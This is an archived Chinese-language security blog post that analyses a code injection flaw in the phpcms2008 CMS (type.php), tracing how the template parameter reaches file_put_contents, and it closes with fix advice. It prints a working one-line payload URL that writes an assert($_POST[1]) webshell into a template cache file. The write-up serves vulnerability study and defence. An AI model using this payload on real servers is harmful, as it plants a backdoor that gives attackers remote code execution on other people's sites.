---
title: Phpcms2008 Type.php Getshell | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/phpcms2008-type-getshell
published_at: '2018-12-16'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- getshell
- PHP
summary: phpcms2008老版本type.php存在代码注入可直接getshell。不过版本过低，使用人数较少，影响范围较小，当作拓展思路不错。
license: 版权归原作者所有
content_hash: sha256:b2b3dcedd6234a8db6284b02a4af95d90da087de210460471cf665aadb11faeb
---

> **原文标题**：Phpcms2008 Type.php Getshell | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/phpcms2008-type-getshell>
> **发布日期**：2018-12-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# Phpcms2008 Type.php Getshell

phpcms2008老版本type.php存在代码注入可直接getshell。不过版本过低，使用人数较少，影响范围较小，当作拓展思路不错。

Y4er2018年12月16日2 分钟阅读

[#getshell](/tags/getshell/)[#PHP](/tags/PHP/)

文章目录

[漏洞简介](#漏洞简介)[漏洞分析](#漏洞分析)[修复建议](#修复建议)[参考链接](#参考链接)

phpcms2008老版本`type.php`存在代码注入可直接getshell。不过版本过低，使用人数较少，影响范围较小，当作拓展思路不错。

## 漏洞简介

当攻击者向装有phpcms2008版本程序的网站发送如下payload时

```php
/type.php?template=tag_(){};@unlink(_FILE_);assert($_POST[1]);{//../rss
```

那么`@unlink(_FILE_);assert($_POST[1]);`这句话会被写入`rss.tpl.php`，即getshell。

## 漏洞分析

![type.php](./images/01.webp)

在`type.php`中`$template`用户可控，并且下方传入了`template()`函数，这个函数是在`/include/global.func.php`定义的，跟进下

![global.func.php](./images/02.webp)

可以看到执行了`template_compile()`函数，继续跟进，这个函数在`/include/template.func.php`中

![template.func.php](./images/03.webp)

在这个方法中，`$template`变量同时被用于`$compiledtplfile`中文件路径的生成，和`$content`中文件内容的生成。

而前文所述的攻击payload将`$template`变量被设置为如下的值

```php
tag_(){};@unlink(_FILE_);assert($_POST[1]);{//../rss
```

所以在`template_compile()`方法中，调用`file_put_contents()`函数时的第一个参数就被写成了`data/cache_template/phpcms_tag_(){};@unlink(_FILE_);assert($_POST[1]);{//../rss.tpl.php`，这将被php解析成`data/cache_template/rss.tpl.php`。

最终，`@unlink(_FILE_);assert($_POST[1]);`将被写入该文件。

## 修复建议

手动过滤`$template`参数，避免输入`{` `(`这类字符被当作路径和脚本内容处理。

升级才是正道，那么老的版本了还有人在用，是有多懒。

## 参考链接

<https://xz.aliyun.com/t/3454>

[← 上一篇**Scms企建v3二次注入任意文件下载**](/posts/scms-sql-download/)

[下一篇 →**Java Web之Servlet**](/posts/java-servlet/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年5月16日6 分钟阅读

## [Trend Micro Mobile Security 认证绕过/文件上传/文件包含 RCE](/posts/trend-micro-mobile-security-rce/)

WFUser权限绕过+setcertificatesconfig文件上传+getWidgetPoolManager文件包含，很明显的组合拳。

[#CVE](/tags/CVE/)[#PHP](/tags/PHP/)[#getshell](/tags/getshell/)[#bypass](/tags/bypass/)[#upload](/tags/upload/)

[→](/posts/trend-micro-mobile-security-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2019年1月7日2 分钟阅读

## [Niushop最新版 Getshell](/posts/niushop-getshell/)

Niushop开源商城采用thinkphp5.0+MySQL开发语言开发,完全开源商城系统,可以用于企业,个人建立自己的网上免费商城,支持开源微信商城,开源小程序,开源新零售。

[#getshell](/tags/getshell/)[#PHP](/tags/PHP/)

[→](/posts/niushop-getshell/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2022年2月22日2 分钟阅读

## [CVE-2022-23131 Zabbix Web Frontend Bypassing the SAML SSO Authentication](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)

zabbix5.4的虚拟机 配置saml sso登录。文章进一步梳理环境搭建、漏洞分析、后利用等内容。

[#CVE](/tags/CVE/)[#zabbix](/tags/zabbix/)[#bypass](/tags/bypass/)[#PHP](/tags/PHP/)

[→](/posts/cve-2022-23131-zabbix-web-frontend-bypassing-the-saml-sso-authentication/)
